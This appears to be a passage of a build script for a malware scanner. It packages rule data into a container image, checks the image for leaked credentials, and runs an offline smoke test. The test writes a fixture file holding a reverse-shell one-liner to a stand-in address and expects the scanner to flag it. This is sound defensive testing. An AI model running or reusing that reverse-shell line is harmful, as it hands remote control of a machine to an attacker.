# 4c. NSRL Modern allowlist
nsrl_date=$(awk -F'"' '/^built[ \t]*=/{print $2; exit}' "$NSRL_SRC/bloom.toml")
nsrl_ver=$(date_to_apk_ver "$nsrl_date")
nsrl_stamp=$(printf 'archs=%s\nspec=%s\nmanifest=%s\n' \
    "$ARCHS" "$data_spec_sha" "$(sha256_file "$NSRL_SRC/bloom.toml")" | sha256_stdin)
nsrl_stage="$WORK_TMP/stage-nsrl"
if [ ! -f "$STAMP_DIR/atomscan-nsrl.stamp" ] \
    || [ "$(cat "$STAMP_DIR/atomscan-nsrl.stamp" 2>/dev/null || true)" != "$nsrl_stamp" ] \
    || ! apks_present atomscan-nsrl; then
    copy_bundle_dir "$NSRL_SRC" "$nsrl_stage/rootfs/var/lib/atomdrift/atomdrift/scan/nsrl-modern"
fi
build_data_apk \
    "atomscan-nsrl" \
    "$nsrl_ver" \
    "NSRL Modern Minimal allowlist Bloom filter for Atomdrift Scan" \
    "NOASSERTION" \
    "$nsrl_stamp" \
    "$nsrl_stage"

# 4d. Feed-specific traits + 24h freshness stamp
traits_pkg="atomscan-traits-$FEED"
traits_date=$(awk -F'"' '/^date[ \t]*=/{print $2; exit}' "$TRAITS_SRC/.cleave-rules.toml")
traits_ver=$(date_to_apk_ver "$traits_date")
traits_compiled_sha="none"
if [ -f "$TRAITS_SRC/rules.compiled" ]; then
    traits_compiled_sha=$(sha256_file "$TRAITS_SRC/rules.compiled")
fi
traits_source_sha="none"
if [ -f "$TRAITS_SRC/rules.source" ]; then
    traits_source_sha=$(sha256_file "$TRAITS_SRC/rules.source")
fi
traits_stamp=$(printf 'ver=%s\nfeed=%s\narchs=%s\nspec=%s\nmeta=%s\ncompiled=%s\nsource=%s\n' \
    "$VERSION" "$FEED" "$ARCHS" "$data_spec_sha" \
    "$(sha256_file "$TRAITS_SRC/.cleave-rules.toml")" \
    "$traits_compiled_sha" "$traits_source_sha" | sha256_stdin)
traits_stage="$WORK_TMP/stage-traits-$FEED"
if [ ! -f "$STAMP_DIR/${traits_pkg}.stamp" ] \
    || [ "$(cat "$STAMP_DIR/${traits_pkg}.stamp" 2>/dev/null || true)" != "$traits_stamp" ] \
    || ! apks_present "$traits_pkg"; then
    copy_bundle_dir "$TRAITS_SRC" "$traits_stage/rootfs/var/lib/atomdrift/atomdrift/cleave/rules-$FEED"
    stamp_dir_in_pkg="$traits_stage/rootfs/var/cache/atomdrift/atomdrift/scan"
    mkdir -p "$stamp_dir_in_pkg"
    printf 'checked_unix = %s\n' "$(date +%s)" >"$stamp_dir_in_pkg/rules-update-${FEED}-${VERSION}.toml"
fi
build_data_apk \
    "$traits_pkg" \
    "$traits_ver" \
    "Compiled cleave detection traits ($FEED feed) for Atomdrift Scan" \
    "$TRAITS_LICENSE" \
    "$traits_stamp" \
    "$traits_stage"

# --- 5. Assemble OCI image via apko ------------------------------------------
apko_yaml="$GEN_DIR/apko-${FEED}.yaml"
# Name the exact packages. Melange only ever adds to the package index, so after
# a downgrade it still lists the newer version, which apko would prefer.
sed -e "s|@FEED@|$FEED|g" \
    -e "s|@VERSION@|$VERSION|g" \
    -e "s|@MODELS_VERSION@|$models_ver|g" \
    -e "s|@BLOOM_VERSION@|$bloom_ver|g" \
    -e "s|@NSRL_VERSION@|$nsrl_ver|g" \
    -e "s|@TRAITS_VERSION@|$traits_ver|g" \
    "$SCRIPT_DIR/apko.yaml.in" >"$apko_yaml"

sbom_dir="$OCI_BUILD_DIR/sbom/$FEED"
mkdir -p "$(dirname "$OUT")" "$sbom_dir"

if [ "$MODE" = multi ]; then
    layout=${LAYOUT_DIR:-$OCI_BUILD_DIR/layout/$FEED}
    rm -rf "$layout"
    mkdir -p "$layout"
    log "Building multi-arch OCI layout ($ARCHS) via apko -> $layout"
    apko build "$apko_yaml" "$OCI_TAG" "$layout" \
        --arch "$ARCHS" \
        --repository-append "$PKG_DIR" \
        --keyring-append "${OCI_SIGNING_KEY}.pub" \
        --cache-dir "$CACHE_DIR/apko" \
        --sbom-path "$sbom_dir" \
        --annotations "org.opencontainers.image.version:$VERSION"
    log "Archiving OCI layout -> $OUT"
    tar -cf "${OUT}.new" -C "$layout" .
    mv -f "${OUT}.new" "$OUT"
    verify_target=$layout
else
    log "Building host-arch Docker tarball ($ARCHS) via apko -> $OUT"
    apko build "$apko_yaml" "$OCI_TAG" "${OUT}.new" \
        --arch "$ARCHS" \
        --repository-append "$PKG_DIR" \
        --keyring-append "${OCI_SIGNING_KEY}.pub" \
        --cache-dir "$CACHE_DIR/apko" \
        --sbom-path "$sbom_dir" \
        --annotations "org.opencontainers.image.version:$VERSION"
    mv -f "${OUT}.new" "$OUT"
    verify_target=$OUT
fi

# --- 6. Verify OCI structure & zero credential leakage -----------------------
if command -v python3 >/dev/null 2>&1; then
    log "Verifying OCI layers and checking for leaked credentials"
    python3 - "$verify_target" "$MODE" "$ARCHS" <<'PY'
import json, pathlib, sys, tarfile

target = pathlib.Path(sys.argv[1])
mode = sys.argv[2]
expected_archs = {
    "x86_64": "amd64",
    "aarch64": "arm64",
}
want = {expected_archs.get(a, a) for a in sys.argv[3].split(",") if a}

def check_layer_tar(fileobj, label, seen_bins):
    with tarfile.open(fileobj=fileobj, mode="r:*") as tf:
        for m in tf.getmembers():
            name = m.name.lstrip("./")
            if (
                "/.tok/" in f"/{name}"
                or name.startswith(".tok/")
                or name.endswith("/.tok")
                or pathlib.PurePosixPath(name).name == "isotope13-api.json"
            ):
                raise SystemExit(f"FAIL: credential path found in {label}: {m.name}")
            if name.startswith("usr/bin/") or name.startswith("bin/"):
                seen_bins.add(pathlib.PurePosixPath(name).name)

def check_required_bins(seen_bins, label):
    for required in ("atomscan", "upx", "innoextract"):
        if required not in seen_bins:
            raise SystemExit(f"FAIL: {required} missing from {label}")
    if not (seen_bins & {"7z", "7za", "7zz", "7zr"}):
        raise SystemExit(f"FAIL: 7z binary missing from {label}")

if mode == "multi":
    index = json.loads((target / "index.json").read_text())
    found = set()
    for desc in index.get("manifests", []):
        digest = desc["digest"].split(":", 1)[1]
        data = json.loads((target / "blobs/sha256" / digest).read_text())
        if "manifests" in data:
            manifests = data["manifests"]
        else:
            manifests = [desc]
        for m in manifests:
            plat = m.get("platform", {})
            arch = plat.get("architecture")
            if not arch or arch == "unknown":
                continue
            found.add(arch)
            mdigest = m["digest"].split(":", 1)[1]
            manifest = json.loads((target / "blobs/sha256" / mdigest).read_text())
            layers = manifest.get("layers", [])
            sizes = ", ".join(f"{l['size'] / (1024*1024):.1f}MiB" for l in layers)
            print(f"  linux/{arch}: {len(layers)} layers [{sizes}]")
            if len(layers) < 5:
                raise SystemExit(f"FAIL: expected >=5 split layers for linux/{arch}, got {len(layers)}")
            cfg_digest = manifest["config"]["digest"].split(":", 1)[1]
            cfg = json.loads((target / "blobs/sha256" / cfg_digest).read_text())
            env_list = cfg.get("config", {}).get("Env", [])
            for item in env_list:
                if item.startswith("SCAN_TOKEN="):
                    raise SystemExit("FAIL: SCAN_TOKEN leaked into image environment")
            seen_bins = set()
            for l in layers:
                ldigest = l["digest"].split(":", 1)[1]
                with (target / "blobs/sha256" / ldigest).open("rb") as fh:
                    check_layer_tar(fh, f"linux/{arch}:{ldigest[:12]}", seen_bins)
            check_required_bins(seen_bins, f"linux/{arch}")
    missing = want - found
    if missing:
        raise SystemExit(f"FAIL: missing architectures in OCI index: {sorted(missing)}")
else:
    with tarfile.open(target, "r:*") as outer:
        m_entry = outer.extractfile("manifest.json")
        if m_entry is None:
            raise SystemExit("FAIL: missing manifest.json in Docker tarball")
        manifest = json.loads(m_entry.read())[0]
        cfg = json.loads(outer.extractfile(manifest["Config"]).read())
        for item in cfg.get("config", {}).get("Env", []):
            if item.startswith("SCAN_TOKEN="):
                raise SystemExit("FAIL: SCAN_TOKEN leaked into image environment")
        layers = manifest.get("Layers", [])
        print(f"  host tarball: {len(layers)} layers")
        if len(layers) < 5:
            raise SystemExit(f"FAIL: expected >=5 split layers, got {len(layers)}")
        seen_bins = set()
        for layer_name in layers:
            check_layer_tar(outer.extractfile(layer_name), layer_name, seen_bins)
        check_required_bins(seen_bins, "host tarball")
PY
fi

# --- 7. Pre-push runtime smoke test (offline CLI on read-only rootfs) --------
# Runs via rootless bubblewrap (bwrap) on Linux for BOTH multi-arch OCI layouts
# and host tarballs (no dockerd needed on pulsar), or via docker/lima/podman on
# hosts without bwrap. Fails closed when --smoke is requested.
smoke_docker() {
    if [ -n "$lima_work" ]; then
        limactl shell --tty=false --workdir / "$lima_instance" sudo docker "$@"
    else
        docker "$@"
    fi
}

check_smoke_rules() {
    rules_text=$1
    printf '%s\n' "$rules_text"
    for src in "^\*[[:space:]]+${FEED}[[:space:]]" "^[[:space:]]*models[[:space:]]" "^[[:space:]]*blooms[[:space:]]" "^[[:space:]]*nsrl[[:space:]]"; do
        line=$(printf '%s\n' "$rules_text" | grep -E "$src" || true)
        [ -n "$line" ] || die "smoke test failed: missing rule source matching '$src'"
        case "$line" in
            *"not installed"*) die "smoke test failed: rule source not installed ($line)" ;;
        esac
    done
}

if [ "$RUN_SMOKE" -eq 1 ]; then
    if [ "$HOST_OS" = Linux ] && command -v bwrap >/dev/null 2>&1; then
        log "Running offline pre-push smoke test via bubblewrap ($WOLFI_HOST_ARCH)"
        SMOKE_ROOTFS=$(mktemp -d "$OCI_BUILD_DIR/tmp/smoke-rootfs.XXXXXXXX")

        # Extract host-arch layers in order into $SMOKE_ROOTFS (handling usrmerge symlinks).
        python3 - "$verify_target" "$MODE" "$WOLFI_HOST_ARCH" "$SMOKE_ROOTFS" <<'PY'
import json, pathlib, subprocess, sys, tarfile

target, mode, wolfi_arch, rootfs = pathlib.Path(sys.argv[1]), sys.argv[2], sys.argv[3], pathlib.Path(sys.argv[4])
oci_arch = {"x86_64": "amd64", "aarch64": "arm64"}[wolfi_arch]

def apply_layer_tar(tar_path):
    # Exclude device nodes (`dev/*`): unprivileged tar cannot mknod, and bwrap
    # mounts a fresh `--dev /dev` inside the sandbox anyway.
    subprocess.run(
        [
            "tar",
            "--no-same-owner",
            "--keep-directory-symlink",
            "--exclude=dev/*",
            "--exclude=./dev/*",
            "-xf",
            str(tar_path),
            "-C",
            str(rootfs),
        ],
        check=True,
    )

if mode == "multi":
    index = json.loads((target / "index.json").read_text())
    layer_paths = None
    for desc in index.get("manifests", []):
        digest = desc["digest"].split(":", 1)[1]
        data = json.loads((target / "blobs/sha256" / digest).read_text())
        manifests = data.get("manifests", [desc])
        for m in manifests:
            if m.get("platform", {}).get("architecture") == oci_arch:
                mdigest = m["digest"].split(":", 1)[1]
                manifest = json.loads((target / "blobs/sha256" / mdigest).read_text())
                layer_paths = [target / "blobs/sha256" / l["digest"].split(":", 1)[1] for l in manifest["layers"]]
                break
        if layer_paths:
            break
    if not layer_paths:
        raise SystemExit(f"FAIL: no linux/{oci_arch} manifest found for smoke test")
    for lp in layer_paths:
        apply_layer_tar(lp)
else:
    extract_tmp = rootfs.parent / (rootfs.name + "-docker")
    extract_tmp.mkdir(parents=True, exist_ok=True)
    try:
        with tarfile.open(target, "r:*") as outer:
            manifest = json.loads(outer.extractfile("manifest.json").read())[0]
            for layer_name in manifest["Layers"]:
                outer.extract(layer_name, path=extract_tmp)
                apply_layer_tar(extract_tmp / layer_name)
    finally:
        subprocess.run(["rm", "-rf", str(extract_tmp)], check=False)
PY

        smoke_dir="$WORK_TMP/smoke-input"
        mkdir -p "$smoke_dir"
        printf '#!/bin/sh\necho hello\n' >"$smoke_dir/clean.sh"
        printf 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n' >"$smoke_dir/hostile.sh"

        bwrap_scan() {
            bwrap \
                --ro-bind "$SMOKE_ROOTFS" / \
                --dev /dev \
                --proc /proc \
                --tmpfs /tmp \
                --tmpfs /var/cache/atomdrift \
                --ro-bind "$smoke_dir" /tmp/scan \
                --unshare-net \
                --clearenv \
                --setenv HOME /home/nonroot \
                --setenv XDG_DATA_HOME /var/lib/atomdrift \
                --setenv XDG_CACHE_HOME /var/cache/atomdrift \
                --setenv SCAN_FEED "$FEED" \
                --setenv SCAN_NO_UPDATE_CHECK 1 \
                --setenv PATH /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin \
                /usr/bin/atomscan "$@"
        }

        got_img_ver=$(bwrap_scan --version)
        printf '%s\n' "$got_img_ver"
        case "$got_img_ver" in
            *"$VERSION"*) ;;
            *) die "smoke test failed: image reported '$got_img_ver', expected $VERSION" ;;
        esac

        rules_out=$(bwrap_scan rules list)
        check_smoke_rules "$rules_out"

        smoke_stderr="$WORK_TMP/smoke.stderr"
        bwrap_scan --offline /tmp/scan/clean.sh 2>"$smoke_stderr"
        if grep -q "required analysis tool not found" "$smoke_stderr"; then
            cat "$smoke_stderr" >&2
            die "smoke test failed: atomscan reported missing analysis tools"
        fi

        hostile_rc=0
        bwrap_scan --offline /tmp/scan/hostile.sh >/dev/null 2>"$smoke_stderr" || hostile_rc=$?
        case "$hostile_rc" in
            1|2) ;;
            *)
                cat "$smoke_stderr" >&2
                die "smoke test failed: hostile fixture exited $hostile_rc (expected 1 hostile or 2 suspicious)"
                ;;
        esac
        log "Offline bubblewrap smoke test passed (benign=0, hostile=$hostile_rc, tools=ok, rules=loaded)"
    else
        if [ "$MODE" = host ] && [ "$HOST_OS" = Darwin ] && [ -z "${MELANGE_RUNNER:-}" ] \
            && command -v limactl >/dev/null 2>&1; then
            ensure_macos_docker
        fi
        runtime=""
        if [ -n "$lima_work" ] || { command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; }; then
            runtime=smoke_docker
        elif command -v podman >/dev/null 2>&1; then
            runtime=podman
        fi
        if [ -z "$runtime" ] || [ "$MODE" != host ]; then
            die "smoke test requested (--smoke) but neither Linux bwrap nor local docker/podman (with --mode host) is available (pass OCI_SMOKE=0 to skip)"
        fi
        log "Running offline container smoke test"
        load_out=$("$runtime" load <"$OUT")
        loaded=$(printf '%s\n' "$load_out" | awk '/Loaded image:/{print $3; exit}')
        [ -n "$loaded" ] || loaded=$OCI_TAG

        got_img_ver=$("$runtime" run --rm --network=none "$loaded" --version)
        printf '%s\n' "$got_img_ver"
        case "$got_img_ver" in
            *"$VERSION"*) ;;
            *) die "smoke test failed: image reported '$got_img_ver', expected $VERSION" ;;
        esac

        rules_out=$("$runtime" run --rm --network=none "$loaded" rules list)
        check_smoke_rules "$rules_out"

        smoke_dir="${lima_work:-$WORK_TMP}/smoke-input"
        mkdir -p "$smoke_dir"
        printf '#!/bin/sh\necho hello\n' >"$smoke_dir/clean.sh"
        printf 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n' >"$smoke_dir/hostile.sh"
        smoke_stderr="$WORK_TMP/smoke.stderr"
        "$runtime" run --rm --network=none --read-only \
            --tmpfs /tmp --tmpfs /var/cache/atomdrift \
            -v "$smoke_dir:/scan:ro" \
            "$loaded" --offline /scan/clean.sh 2>"$smoke_stderr"
        if grep -q "required analysis tool not found" "$smoke_stderr"; then
            cat "$smoke_stderr" >&2
            die "smoke test failed: atomscan reported missing analysis tools"
        fi

        hostile_rc=0
        "$runtime" run --rm --network=none --read-only \
            --tmpfs /tmp --tmpfs /var/cache/atomdrift \
            -v "$smoke_dir:/scan:ro" \
            "$loaded" --offline /scan/hostile.sh >/dev/null 2>"$smoke_stderr" || hostile_rc=$?
        case "$hostile_rc" in
            1|2) ;;
            *)
                cat "$smoke_stderr" >&2
                die "smoke test failed: hostile fixture exited $hostile_rc (expected 1 hostile or 2 suspicious)"
                ;;
        esac
        log "Offline smoke test passed (benign=0, hostile=$hostile_rc, tools=ok, rules=loaded)"
    fi
fi

log "Done: $OUT"
